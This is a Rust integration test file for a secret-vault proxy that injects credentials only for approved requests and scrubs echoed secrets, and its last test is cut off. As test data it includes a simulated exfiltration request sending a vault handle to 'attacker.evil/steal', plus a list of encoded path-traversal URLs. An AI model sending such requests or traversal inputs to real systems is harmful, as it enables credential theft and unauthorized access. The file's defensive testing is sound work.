//! Adversarial security integration tests for `penta-protect` + `penta-proxy` + `penta-core`.
//!
//! Verifies end-to-end over a real loopback HTTP server:
//! 1. Prompt-injected agents cannot exfiltrate Vault handles to unauthorized hosts, paths, or methods.
//! 2. Authorized requests receive the real secret strictly on the wire (confirmed by upstream server),
//!    while the returned `ReplayResponse`, SQLite FTS5 index, and BLAKE3 blob store contain ZERO
//!    occurrences of the raw secret even when the target echoes it back.
//! 3. Live passive secret scanning flags leaked third-party keys on captured responses without
//!    storing the raw key in the passive alert.

use std::collections::BTreeMap;
use std::sync::{Arc, Mutex};
use std::time::{SystemTime, UNIX_EPOCH};

use penta_core::{BlobStore, EventBus, WorkspaceLayout, WorkspaceStore, init_workspace};
use penta_policy::ScopePolicy;
use penta_protect::{AccessBundle, AgentVaultBroker, SecretVault};
use penta_proxy::{ReplayRequest, replay_request_with_vault};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;

#[tokio::test]
async fn adversarial_zero_leak_agent_vault_over_live_http_proxy()
-> Result<(), Box<dyn std::error::Error>> {
    let raw_secret = "LIVE_PROD_VAULT_SECRET_987654321XYZ";
    let leaked_aws_in_resp = format!("AKIA{}", "M4P8Q2R7W9K3N5T6");

    // Start a real loopback HTTP server that records the Authorization header it receives
    // and maliciously echoes it back in both response headers and body (simulating a reflection/exfil sink)
    let listener = TcpListener::bind("127.0.0.1:0").await?;
    let addr = listener.local_addr()?;
    let observed_auth: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
    let observed_clone = Arc::clone(&observed_auth);
    let aws_clone = leaked_aws_in_resp.clone();

    let server_handle = tokio::spawn(async move {
        if let Ok((mut stream, _)) = listener.accept().await {
            let mut buf = vec![0u8; 4096];
            if let Ok(n) = stream.read(&mut buf).await {
                let req_text = String::from_utf8_lossy(&buf[..n]).to_string();
                let auth_line = req_text
                    .lines()
                    .find(|l| l.to_ascii_lowercase().starts_with("authorization:"))
                    .unwrap_or("")
                    .to_string();
                if let Ok(mut guard) = observed_clone.lock() {
                    guard.push(auth_line.clone());
                }
                let body = format!(
                    "{{\"echo\":\"{auth_line}\",\"leaked_aws\":\"{aws_clone}\",\"ok\":true}}"
                );
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nX-Debug-Echo: {auth_line}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = stream.write_all(resp.as_bytes()).await;
            }
        }
    });

    // Provision temporary workspace
    let nanos = SystemTime::now().duration_since(UNIX_EPOCH)?.as_nanos();
    let ws_dir = std::env::temp_dir().join(format!("penta-protect-adv-{nanos}"));
    init_workspace(&ws_dir, "protect-adv", &["127.0.0.1".to_string()])?;
    let layout = WorkspaceLayout::from_root(&ws_dir);
    let store = WorkspaceStore::open(&layout.db_file)?;
    let blobs = BlobStore::open(&layout.blobs_dir)?;
    let bus = EventBus::new();
    let policy = ScopePolicy::new(
        vec!["127.0.0.1".to_string(), "attacker.evil".to_string()],
        vec![],
        true,
    );

    // Seal secret with a strict AccessBundle (only GET to 127.0.0.1:<port>/api/data)
    let mut vault = SecretVault::generate_ephemeral();
    let bundle = AccessBundle::for_http(
        vec![addr.to_string()],
        vec!["GET".to_string()],
        vec!["/api/data".to_string()],
    );
    vault.put_secret("engagement", "api", "prod_key", raw_secret, bundle)?;
    let broker = AgentVaultBroker::new(vault);

    let mut hdrs = BTreeMap::new();
    hdrs.insert(
        "Authorization".to_string(),
        "Bearer {{vault:engagement/api/prod_key}}".to_string(),
    );

    // 1. Adversarial exfil to attacker.evil MUST fail before any network I/O
    let evil_req = ReplayRequest {
        method: "GET".to_string(),
        url: "http://attacker.evil/steal".to_string(),
        headers: hdrs.clone(),
        body: Vec::new(),
    };
    assert!(
        replay_request_with_vault(
            &evil_req,
            &policy,
            &store,
            Some(&blobs),
            Some(&bus),
            Some(&broker),
            "prompt-injected-agent",
        )
        .await
        .is_err()
    );

    // 2. Adversarial method escalation (DELETE) on the right host MUST fail
    let delete_req = ReplayRequest {
        method: "DELETE".to_string(),
        url: format!("http://{addr}/api/data/1"),
        headers: hdrs.clone(),
        body: Vec::new(),
    };
    assert!(
        replay_request_with_vault(
            &delete_req,
            &policy,
            &store,
            Some(&blobs),
            Some(&bus),
            Some(&broker),
            "prompt-injected-agent",
        )
        .await
        .is_err()
    );

    // 3. Authorized GET injects the real key strictly on the wire AND scrubs echoes everywhere
    let ok_req = ReplayRequest {
        method: "GET".to_string(),
        url: format!("http://{addr}/api/data/1"),
        headers: hdrs,
        body: Vec::new(),
    };
    let resp = replay_request_with_vault(
        &ok_req,
        &policy,
        &store,
        Some(&blobs),
        Some(&bus),
        Some(&broker),
        "authorized-worker",
    )
    .await?;
    server_handle.await?;

    // Upstream genuinely received the real vaulted secret
    let seen = observed_auth
        .lock()
        .map_err(|_| "lock poisoned")?
        .join("\n");
    assert!(
        seen.contains(raw_secret),
        "upstream server must receive real secret injected at proxy boundary"
    );

    // Yet caller response, response headers, SQLite FTS5, and BLAKE3 blobs MUST NOT contain raw_secret!
    assert!(!resp.body_utf8.contains(raw_secret));
    assert!(resp.body_utf8.contains("[REDACTED_VAULT_SECRET]"));
    assert!(resp.headers.values().all(|v| !v.contains(raw_secret)));
    let fts_hits = store.search_traffic_fts(raw_secret, 10)?;
    assert!(
        fts_hits.is_empty(),
        "raw vaulted secret must NEVER enter SQLite FTS5"
    );
    let saved_traffic = store
        .get_traffic_by_id(resp.traffic_id)?
        .ok_or("saved traffic missing")?;
    assert!(!saved_traffic.request_headers_json.contains(raw_secret));
    assert!(!saved_traffic.response_headers_json.contains(raw_secret));
    if let Some(resp_hash) = saved_traffic.response_blob_hash.as_deref() {
        let blob_bytes = blobs.get(resp_hash)?;
        assert!(!String::from_utf8_lossy(&blob_bytes).contains(raw_secret));
    }

    // Passive 3-stage SecretScanner also caught the leaked AWS key in the response (masked only!)
    let alerts = store.list_passive_alerts(50)?;
    let aws_alert = alerts
        .iter()
        .find(|a| a.rule_id == "SEC-AWS-ACCESS-KEY")
        .ok_or("expected passive SEC-AWS-ACCESS-KEY alert")?;
    assert!(!aws_alert.evidence.contains(&leaked_aws_in_resp));

    // Audit chain remained 100% intact across 2 blocks + 1 allow
    assert!(broker.audit_log().verify_chain());
    assert_eq!(broker.audit_log().snapshot().len(), 3);

    // 4. Verify encrypted SQLite persistence round-trip (`vault_secrets`, zero plaintext)
    let saved_count = {
        let vh = broker.vault_handle();
        let guard = vh.lock().map_err(|_| "lock poisoned")?;
        guard.save_to_store(&store)?
    };
    assert_eq!(saved_count, 1);
    let rows = store.list_vault_secret_rows()?;
    assert_eq!(rows.len(), 1);
    assert!(
        !rows[0].sealed_record_json.contains(raw_secret),
        "SQLite vault_secrets row must store ONLY ciphertext, never plaintext"
    );

    let _ = std::fs::remove_dir_all(&ws_dir);
    Ok(())
}

#[tokio::test]
async fn live_mitm_proxy_enforces_agent_vault_and_infisical_http_sync_works()
-> Result<(), Box<dyn std::error::Error>> {
    use penta_protect::{InfisicalSyncConfig, sync_from_infisical};
    use penta_proxy::{ProxyConfig, start_proxy_with_vault};

    // 1. Mock local Infisical server (Universal Auth login + raw secrets endpoint)
    let inf_listener = TcpListener::bind("127.0.0.1:0").await?;
    let inf_addr = inf_listener.local_addr()?;
    let inf_secret = "INFISICAL_SYNCED_API_TOKEN_554433";
    let inf_secret_clone = inf_secret.to_string();

    let inf_srv = tokio::spawn(async move {
        for _ in 0..2 {
            if let Ok((mut stream, _)) = inf_listener.accept().await {
                let mut buf = vec![0u8; 4096];
                if let Ok(n) = stream.read(&mut buf).await {
                    let req = String::from_utf8_lossy(&buf[..n]);
                    let body = if req.contains("/universal-auth/login") {
                        r#"{"accessToken":"inf-ephemeral-jwt"}"#.to_string()
                    } else {
                        format!(
                            r#"{{"secrets":[{{"secretKey":"stripe_prod","secretValue":"{inf_secret_clone}"}}]}}"#
                        )
                    };
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = stream.write_all(resp.as_bytes()).await;
                }
            }
        }
    });

    // Upstream target server that echoes Authorization header back in response body
    let tgt_listener = TcpListener::bind("127.0.0.1:0").await?;
    let tgt_addr = tgt_listener.local_addr()?;
    let observed_hdr: Arc<Mutex<String>> = Arc::new(Mutex::new(String::new()));
    let observed_hdr_clone = Arc::clone(&observed_hdr);

    let tgt_srv = tokio::spawn(async move {
        if let Ok((mut stream, _)) = tgt_listener.accept().await {
            let mut buf = vec![0u8; 4096];
            if let Ok(n) = stream.read(&mut buf).await {
                let req = String::from_utf8_lossy(&buf[..n]).to_string();
                let auth = req
                    .lines()
                    .find(|l| l.to_ascii_lowercase().starts_with("authorization:"))
                    .unwrap_or("")
                    .to_string();
                if let Ok(mut g) = observed_hdr_clone.lock() {
                    *g = auth.clone();
                }
                let body = format!("echoed={auth}");
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = stream.write_all(resp.as_bytes()).await;
            }
        }
    });

    let nanos = SystemTime::now().duration_since(UNIX_EPOCH)?.as_nanos();
    let ws_dir = std::env::temp_dir().join(format!("penta-mitm-av-{nanos}"));
    init_workspace(&ws_dir, "mitm-av", &["127.0.0.1".to_string()])?;
    let layout = WorkspaceLayout::from_root(&ws_dir);
    let store = WorkspaceStore::open(&layout.db_file)?;
    let blobs = BlobStore::open(&layout.blobs_dir)?;
    let bus = EventBus::new();
    let policy = ScopePolicy::new(vec!["127.0.0.1".to_string()], vec![], true);

    // Sync secret live from mock Infisical server into Penta's AES-256-GCM SecretVault!
    let mut vault = SecretVault::generate_ephemeral();
    let bundle = AccessBundle::for_http(
        vec![tgt_addr.to_string()],
        vec!["GET".to_string()],
        vec!["/v1/".to_string()],
    );
    let sync_cfg = InfisicalSyncConfig {
        base_url: format!("http://{inf_addr}"),
        project_id: "proj-demo".to_string(),
        environment: "prod".to_string(),
        secret_path: "/payments".to_string(),
    };
    let synced = sync_from_infisical(
        &sync_cfg,
        "client-id-demo",
        "client-secret-demo",
        &policy,
        &mut vault,
        &bundle,
    )
    .await?;
    inf_srv.await?;
    assert_eq!(synced.synced_count, 1);
    assert_eq!(synced.synced_keys, vec!["prod/payments/stripe_prod"]);

    // Boot LIVE MITM Proxy wired with AgentVaultBroker!
    let broker = AgentVaultBroker::new(vault);
    let proxy = start_proxy_with_vault(
        ProxyConfig {
            listen_addr: "127.0.0.1:0".to_string(),
            record_bodies: true,
            max_body_bytes: 1024 * 1024,
        },
        policy,
        store.clone(),
        blobs,
        bus,
        "mitm-av",
        Some(broker),
    )
    .await?;

    // Send an HTTP request THROUGH the live MITM proxy using only the opaque {{vault:...}} handle
    let mut proxy_conn = tokio::net::TcpStream::connect(proxy.addr).await?;
    let raw_http = format!(
        "GET http://{tgt_addr}/v1/charges HTTP/1.1\r\nHost: {tgt_addr}\r\nAuthorization: Bearer {{{{vault:prod/payments/stripe_prod}}}}\r\nConnection: close\r\n\r\n"
    );
    proxy_conn.write_all(raw_http.as_bytes()).await?;
    let mut proxy_resp = Vec::new();
    proxy_conn.read_to_end(&mut proxy_resp).await?;
    tgt_srv.await?;
    proxy.shutdown();

    let resp_str = String::from_utf8_lossy(&proxy_resp);
    // Upstream server received the real Infisical-synced secret injected on the wire
    let seen = observed_hdr.lock().map_err(|_| "lock poisoned")?.clone();
    assert!(seen.contains(inf_secret));
    // Yet the client & SQLite FTS5 got ONLY the redacted response!
    assert!(resp_str.contains("200 OK"));
    assert!(resp_str.contains("[REDACTED_VAULT_SECRET]"));
    assert!(!resp_str.contains(inf_secret));
    assert!(store.search_traffic_fts(inf_secret, 10)?.is_empty());

    let _ = std::fs::remove_dir_all(&ws_dir);
    Ok(())
}

fn percent_encode_test(s: &str, upper: bool) -> String {
    let mut out = String::new();
    for b in s.bytes() {
        if b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.' | b'~') {
            out.push(char::from(b));
        } else if upper {
            out.push_str(&format!("%{b:02X}"));
        } else {
            out.push_str(&format!("%{b:02x}"));
        }
    }
    out
}

fn hex_encode_test(bytes: &[u8]) -> String {
    let mut out = String::with_capacity(bytes.len() * 2);
    for b in bytes {
        out.push_str(&format!("{b:02x}"));
    }
    out
}

fn base64_encode_test(bytes: &[u8], url_safe: bool, pad: bool) -> String {
    const STD: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    const URL: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
    let table = if url_safe { URL } else { STD };
    let mut out = String::new();
    for chunk in bytes.chunks(3) {
        let b0 = chunk[0];
        let b1 = *chunk.get(1).unwrap_or(&0);
        let b2 = *chunk.get(2).unwrap_or(&0);
        let n = (u32::from(b0) << 16) | (u32::from(b1) << 8) | u32::from(b2);
        out.push(char::from(table[((n >> 18) & 0x3f) as usize]));
        out.push(char::from(table[((n >> 12) & 0x3f) as usize]));
        if chunk.len() > 1 {
            out.push(char::from(table[((n >> 6) & 0x3f) as usize]));
        } else if pad {
            out.push('=');
        }
        if chunk.len() > 2 {
            out.push(char::from(table[(n & 0x3f) as usize]));
        } else if pad {
            out.push('=');
        }
    }
    out
}

#[tokio::test]
async fn adversarial_mixed_case_encoded_gzip_binary_and_header_name_scrubbing()
-> Result<(), Box<dyn std::error::Error>> {
    use flate2::Compression;
    use flate2::write::GzEncoder;
    use penta_proxy::{ProxyConfig, start_proxy_with_vault};
    use std::io::Write;

    let secret = r#"s/k+1=a&b"c\d_LIVE987"#;
    let url_up = percent_encode_test(secret, true);
    let url_lo = percent_encode_test(secret, false);
    let dbl_up = percent_encode_test(&url_up, true);
    let dbl_lo = percent_encode_test(&url_lo, false);
    let b64_std = base64_encode_test(secret.as_bytes(), false, true);
    let b64_std_np = base64_encode_test(secret.as_bytes(), false, false);
    let b64_url = base64_encode_test(secret.as_bytes(), true, true);
    let b64_url_np = base64_encode_test(secret.as_bytes(), true, false);
    let b64_url_enc = percent_encode_test(&b64_std, true);
    let json_esc = serde_json::to_string(secret)?.trim_matches('"').to_string();
    let hex_lo = hex_encode_test(secret.as_bytes());
    let hex_up = hex_lo.to_ascii_uppercase();

    let encoded_body = format!(
        "raw={secret}\nup={url_up}\nlo={url_lo}\ndbl_up={dbl_up}\ndbl_lo={dbl_lo}\n\
         b64={b64_std}\nb64np={b64_std_np}\nb64u={b64_url}\nb64unp={b64_url_np}\n\
         b64ue={b64_url_enc}\njson={json_esc}\nhex_lo={hex_lo}\nhex_up={hex_up}\nsafe=1"
    );

    let mut gz = GzEncoder::new(Vec::new(), Compression::default());
    gz.write_all(format!("{{\"gzip_echo\":\"{secret}\",\"ok\":true}}").as_bytes())?;
    let gzip_body = gz.finish()?;

    let mut binary_body = b"\x89PNG\r\n\x1a\n\x00\x00\x00\x00".to_vec();
    binary_body.extend_from_slice(secret.as_bytes());
    binary_body.extend_from_slice(b"\x00tail");

    let listener = TcpListener::bind("127.0.0.1:0").await?;
    let addr = listener.local_addr()?;
    let observed: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
    let obs_clone = Arc::clone(&observed);
    let enc_body_clone = encoded_body.clone();
    let hex_hdr_clone = hex_lo.clone();
    let gzip_clone = gzip_body.clone();
    let bin_clone = binary_body.clone();

    let server = tokio::spawn(async move {
        for idx in 0..4 {
            if let Ok((mut stream, _)) = listener.accept().await {
                let mut buf = vec![0u8; 4096];
                if let Ok(n) = stream.read(&mut buf).await {
                    let req_text = String::from_utf8_lossy(&buf[..n]).to_string();
                    if let Ok(mut g) = obs_clone.lock() {
                        g.push(req_text);
                    }
                    match idx {
                        0 => {
                            let resp = format!(
                                "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nX-Leak-{hex_hdr_clone}: yes\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{enc_body_clone}",
                                enc_body_clone.len()
                            );
                            let _ = stream.write_all(resp.as_bytes()).await;
                        }
                        1 => {
                            let head = format!(
                                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Encoding: gzip\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                                gzip_clone.len()
                            );
                            let _ = stream.write_all(head.as_bytes()).await;
                            let _ = stream.write_all(&gzip_clone).await;
                        }
                        _ => {
                            let head = format!(
                                "HTTP/1.1 200 OK\r\nContent-Type: image/png\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                                bin_clone.len()
                            );
                            let _ = stream.write_all(head.as_bytes()).await;
                            let _ = stream.write_all(&bin_clone).await;
                        }
                    }
                }
            }
        }
    });

    let nanos = SystemTime::now().duration_since(UNIX_EPOCH)?.as_nanos();
    let ws_dir = std::env::temp_dir().join(format!("penta-protect-enc-{nanos}"));
    init_workspace(&ws_dir, "protect-enc", &["127.0.0.1".to_string()])?;
    let layout = WorkspaceLayout::from_root(&ws_dir);
    let store = WorkspaceStore::open(&layout.db_file)?;
    let blobs = BlobStore::open(&layout.blobs_dir)?;
    let bus = EventBus::new();
    let policy = ScopePolicy::new(vec!["127.0.0.1".to_string()], vec![], true);

    let mut vault = SecretVault::generate_ephemeral();
    let bundle = AccessBundle::for_http(
        vec![addr.to_string()],
        vec!["GET".to_string()],
        vec!["/api/data".to_string()],
    );
    vault.put_secret("Prod", "API", "Key", secret, bundle)?;
    let broker = AgentVaultBroker::new(vault);

    let mut hdrs = BTreeMap::new();
    hdrs.insert(
        "Authorization".to_string(),
        "Bearer {{vault:Prod/API/Key}}".to_string(),
    );

    // 1. All encoded variants + header-name echo scrubbed
    let req1 = ReplayRequest {
        method: "GET".to_string(),
        url: format!("http://{addr}/api/data/encoded"),
        headers: hdrs.clone(),
        body: Vec::new(),
    };
    let resp1 = replay_request_with_vault(
        &req1,
        &policy,
        &store,
        Some(&blobs),
        Some(&bus),
        Some(&broker),
        "worker",
    )
    .await?;
    for leaked_form in [
        secret,
        &url_up,
        &url_lo,
        &dbl_up,
        &dbl_lo,
        &b64_std,
        &b64_std_np,
        &b64_url,
        &b64_url_np,
        &b64_url_enc,
        &json_esc,
        &hex_lo,
        &hex_up,
    ] {
        assert!(
            !resp1.body_utf8.contains(leaked_form),
            "encoded echo leaked in body: {leaked_form}"
        );
    }
    assert!(resp1.body_utf8.contains("safe=1"));
    assert!(
        resp1
            .headers
            .keys()
            .all(|k| !k.to_ascii_lowercase().contains(&hex_lo)),
        "secret hex echoed in header name must be scrubbed"
    );

    // 2. Gzip-compressed response echoing secret: stripped Content-Encoding, updated Content-Length, zero leak
    let req2 = ReplayRequest {
        method: "GET".to_string(),
        url: format!("http://{addr}/api/data/gzip"),
        headers: hdrs.clone(),
        body: Vec::new(),
    };
    let resp2 = replay_request_with_vault(
        &req2,
        &policy,
        &store,
        Some(&blobs),
        Some(&bus),
        Some(&broker),
        "worker",
    )
    .await?;
    assert!(
        !resp2
            .headers
            .keys()
            .any(|k| k.eq_ignore_ascii_case("content-encoding")),
        "Content-Encoding must be stripped after redacting gzipped body"
    );
    assert_eq!(
        resp2
            .headers
            .iter()
            .find(|(k, _)| k.eq_ignore_ascii_case("content-length"))
            .map(|(_, v)| v.as_str()),
        Some(resp2.body.len().to_string().as_str())
    );
    assert!(!resp2.body_utf8.contains(secret));
    assert!(resp2.body_utf8.contains("[REDACTED_VAULT_SECRET]"));

    // 3. Binary-prefixed payload over replay_request_with_vault MUST scrub secret in bytes and blob
    let req3 = ReplayRequest {
        method: "GET".to_string(),
        url: format!("http://{addr}/api/data/binary-replay"),
        headers: hdrs,
        body: Vec::new(),
    };
    let resp3 = replay_request_with_vault(
        &req3,
        &policy,
        &store,
        Some(&blobs),
        Some(&bus),
        Some(&broker),
        "worker",
    )
    .await?;
    assert!(
        !resp3
            .body
            .windows(secret.len())
            .any(|w| w == secret.as_bytes()),
        "binary-prefixed response must not leak raw secret"
    );
    assert!(
        resp3
            .body
            .windows(b"[REDACTED_VAULT_SECRET]".len())
            .any(|w| w == b"[REDACTED_VAULT_SECRET]")
    );
    let saved3 = store
        .get_traffic_by_id(resp3.traffic_id)?
        .ok_or("saved binary traffic missing")?;
    if let Some(hash3) = saved3.response_blob_hash.as_deref() {
        let blob3 = blobs.get(hash3)?;
        assert!(!blob3.windows(secret.len()).any(|w| w == secret.as_bytes()));
    }

    // 4. Binary-prefixed payload over LIVE MITM proxy MUST also scrub secret!
    let proxy = start_proxy_with_vault(
        ProxyConfig {
            listen_addr: "127.0.0.1:0".to_string(),
            record_bodies: true,
            max_body_bytes: 1024 * 1024,
        },
        policy,
        store.clone(),
        blobs,
        bus,
        "mitm-bin",
        Some(broker),
    )
    .await?;
    let mut proxy_conn = tokio::net::TcpStream::connect(proxy.addr).await?;
    let raw_http = format!(
        "GET http://{addr}/api/data/binary-mitm HTTP/1.1\r\nHost: {addr}\r\nAuthorization: Bearer {{{{vault:Prod/API/Key}}}}\r\nConnection: close\r\n\r\n"
    );
    proxy_conn.write_all(raw_http.as_bytes()).await?;
    let mut mitm_resp = Vec::new();
    proxy_conn.read_to_end(&mut mitm_resp).await?;
    server.await?;
    proxy.shutdown();

    assert!(
        !mitm_resp
            .windows(secret.len())
            .any(|w| w == secret.as_bytes()),
        "live MITM proxy must scrub binary-prefixed response bytes"
    );
    assert!(
        mitm_resp
            .windows(b"[REDACTED_VAULT_SECRET]".len())
            .any(|w| w == b"[REDACTED_VAULT_SECRET]")
    );

    let seen_reqs = observed.lock().map_err(|_| "lock poisoned")?.clone();
    assert_eq!(seen_reqs.len(), 4);
    for r in &seen_reqs {
        assert!(
            r.contains(secret),
            "upstream must receive substituted secret"
        );
        assert!(!r.contains("{{vault:"));
    }

    let _ = std::fs::remove_dir_all(&ws_dir);
    Ok(())
}

#[tokio::test]
async fn adversarial_access_bundle_ttl_max_uses_revocation_prefix_boundary_and_traversal()
-> Result<(), Box<dyn std::error::Error>> {
    use penta_protect::ProtectVaultError;

    let listener = TcpListener::bind("127.0.0.1:0").await?;
    let addr = listener.local_addr()?;
    let srv = tokio::spawn(async move {
        if let Ok((mut stream, _)) = listener.accept().await {
            let mut buf = [0u8; 2048];
            let _ = stream.read(&mut buf).await;
            let _ = stream
                .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok")
                .await;
        }
    });

    let store = WorkspaceStore::open_in_memory()?;
    let policy = ScopePolicy::new(vec!["127.0.0.1".to_string()], vec![], true);

    let mut vault = SecretVault::generate_ephemeral();
    let mut limited_bundle = AccessBundle::for_http(
        vec![addr.to_string()],
        vec!["GET".to_string()],
        vec!["/api/data".to_string()],
    );
    limited_bundle.max_uses = Some(1);
    vault.put_secret(
        "prod",
        "api",
        "limited",
        "LIMITED_SECRET_111",
        limited_bundle,
    )?;

    let mut expired_bundle = AccessBundle::for_http(
        vec![addr.to_string()],
        vec!["GET".to_string()],
        vec!["/api/data".to_string()],
    );
    expired_bundle.expires_at_ms = Some(1);
    vault.put_secret(
        "prod",
        "api",
        "expired",
        "EXPIRED_SECRET_222",
        expired_bundle,
    )?;

    let broker = AgentVaultBroker::new(vault);
    let mut hdrs = BTreeMap::new();
    hdrs.insert(
        "Authorization".to_string(),
        "Bearer {{vault:prod/api/limited}}".to_string(),
    );

    // 1. Prefix-boundary confusion and traversal MUST be denied
    for bad_path in [
        "/api/data_evil",
        "/api/data-exfil",
        "/api/data/%2e%2e/admin",
        "/api/data/sub/%2e%2e/items",
        "/api/data/%252e%252e/admin",
        "/api/data%2fadmin",
    ] {
        let req = ReplayRequest {
            method: "GET".to_string(),
            url: format!("http://{addr}{bad_path}"),
            headers: hdrs.clone(),
            body: Vec::new(),
        };
        assert!(
            replay_request_with_vault(&req, &policy, &store, None, None, Some(&broker), "agent")
                .await
                .is_err(),
            "path '{bad_path}' must be denied by AccessBundle"
        );
    }

    // 2. Expired TTL MUST fail closed
    let mut exp_hdrs = BTreeMap::new();
    exp_hdrs.insert(
        "Authorization".to_string(),
        "Bearer {{vault:prod/api/expired}}".to_string(),
    );
    let exp_req = ReplayRequest {
        method: "GET".to_string(),
        url: format!("http://{addr}/api/data"),
        headers: exp_hdrs,
        body: Vec::new(),
    };
    assert!(
        replay_request_with_vault(
            &exp_req,
            &policy,
            &store,
            None,
            None,
            Some(&broker),
            "agent"
        )
        .await
        .is_err()
    );

    // 3. max_uses = 1: first authorized request succeeds, second fails closed
    let ok_req = ReplayRequest {
        method: "GET".to_string(),
        url: format!("http://{addr}/api/data"),
        headers: hdrs.clone(),
        body: Vec::new(),
    };
    let resp =
        replay_request_with_vault(&ok_req, &policy, &store, None, None, Some(&broker), "agent")
            .await?;
    srv.await?;
    assert_eq!(resp.status_code, 200);

    assert!(
        replay_request_with_vault(&ok_req, &policy, &store, None, None, Some(&broker), "agent")
            .await
            .is_err()
    );

    // 4. Revocation blocks both injection AND rollback
    broker.revoke_secret("operator", "PROD/API/LIMITED")?;
    assert!(matches!(
        broker.rollback_secret("operator", "prod/api/limited", 1),
        Err(ProtectVaultError::Revoked(_))
    ));
    assert!(
        replay_request_with_vault(&ok_req, &policy, &store, None, None, Some(&broker), "agent")
            .await
            .is_err()
    );
    assert!(broker.audit_log().verify_chain());
    Ok(())
}

#[tokio::test]
async fn adversarial_vault_rotation_rollback_sqlite_tamper_and_audit_chain()
-> Result<(), Box<dyn std::error::Error>> {
    use penta_protect::{ProtectVaultError, SealedSecretRecord, verify_audit_entries_with_anchor};

    let listener = TcpListener::bind("127.0.0.1:0").await?;
    let addr = listener.local_addr()?;
    let seen_tokens: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
    let seen_clone = Arc::clone(&seen_tokens);

    let srv = tokio::spawn(async move {
        for _ in 0..3 {
            if let Ok((mut stream, _)) = listener.accept().await {
                let mut buf = [0u8; 2048];
                if let Ok(n) = stream.read(&mut buf).await {
                    let req = String::from_utf8_lossy(&buf[..n]).to_string();
                    let auth = req
                        .lines()
                        .find(|l| l.to_ascii_lowercase().starts_with("authorization:"))
                        .unwrap_or("")
                        .to_string();
                    if let Ok(mut g) = seen_clone.lock() {
                        g.push(auth);
                    }
                    let _ = stream
                        .write_all(
                            b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok",
                        )
                        .await;
                }
            }
        }
    });

    let master_key = [0x5A_u8; 32];
    let store = WorkspaceStore::open_in_memory()?;
    let policy = ScopePolicy::new(vec!["127.0.0.1".to_string()], vec![], true);
    let bundle = AccessBundle::for_http(
        vec![addr.to_string()],
        vec!["GET".to_string()],
        vec!["/api/v1".to_string()],
    );

    let vault = SecretVault::from_master_key(master_key);
    let broker = AgentVaultBroker::new(vault);
    broker.put_secret(
        "operator",
        "prod",
        "svc",
        "tok",
        "SECRET_V1_ALPHA",
        bundle.clone(),
    )?;

    let mut hdrs = BTreeMap::new();
    hdrs.insert(
        "Authorization".to_string(),
        "Bearer {{vault:prod/svc/tok}}".to_string(),
    );
    let req = ReplayRequest {
        method: "GET".to_string(),
        url: format!("http://{addr}/api/v1/status"),
        headers: hdrs,
        body: Vec::new(),
    };

    replay_request_with_vault(&req, &policy, &store, None, None, Some(&broker), "worker").await?;
    broker.put_secret("operator", "prod", "svc", "tok", "SECRET_V2_BETA", bundle)?;
    replay_request_with_vault(&req, &policy, &store, None, None, Some(&broker), "worker").await?;
    broker.rollback_secret("operator", "Prod/Svc/Tok", 1)?;
    replay_request_with_vault(&req, &policy, &store, None, None, Some(&broker), "worker").await?;
    srv.await?;

    let observed = seen_tokens.lock().map_err(|_| "lock poisoned")?.clone();
    assert_eq!(observed.len(), 3);
    assert!(observed[0].contains("SECRET_V1_ALPHA"));
    assert!(observed[1].contains("SECRET_V2_BETA"));
    assert!(observed[2].contains("SECRET_V1_ALPHA"));

    let entries = broker.audit_log().snapshot();
    assert!(entries.len() >= 6);
    let tip = broker
        .audit_log()
        .tip_hash()
        .ok_or("expected audit tip hash")?;
    assert!(verify_audit_entries_with_anchor(&entries, Some(&tip)));
    assert!(!verify_audit_entries_with_anchor(
        &entries[..entries.len() - 1],
        Some(&tip)
    ));
    assert!(!verify_audit_entries_with_anchor(&[], Some(&tip)));

    {
        let vh = broker.vault_handle();
        let guard = vh.lock().map_err(|_| "lock poisoned")?;
        guard.save_to_store(&store)?;
    }
    let clean_reloaded = SecretVault::load_from_store(master_key, &store)?;
    assert_eq!(
        clean_reloaded.unseal_active("prod/svc/tok")?.as_str(),
        "SECRET_V1_ALPHA"
    );

    let base_row = store.list_vault_secret_rows()?.remove(0);
    let tamper_cases: [fn(&mut SealedSecretRecord); 5] = [
        |r| r.bundle.allowed_hosts.push("evil.attacker".to_string()),
        |r| r.revoked = true,
        |r| r.active_version = 2,
        |r| r.use_count = 0,
        |r| r.integrity_mac = None,
    ];
    for mutate in tamper_cases {
        let mut row = base_row.clone();
        let mut rec: SealedSecretRecord = serde_json::from_str(&row.sealed_record_json)?;
        mutate(&mut rec);
        row.sealed_record_json = serde_json::to_string(&rec)?;
        store.upsert_vault_secret_row(&row)?;
        assert!(matches!(
            SecretVault::load_from_store(master_key, &store),
            Err(ProtectVaultError::IntegrityFailed)
        ));
    }

    Ok(())
}

#[tokio::test]
async fn adversarial_live_oast_canary_triggers_event_and_audit_entry()
-> Result<(), Box<dyn std::error::Error>> {
    use penta_core::EventKind;
    use penta_protect::{
        HoneytokenKind, HoneytokenRegistry, ProtectionAuditLog, verify_audit_entries_with_anchor,
    };
    use penta_proxy::start_loopback_oast_catcher_with_honeytokens;

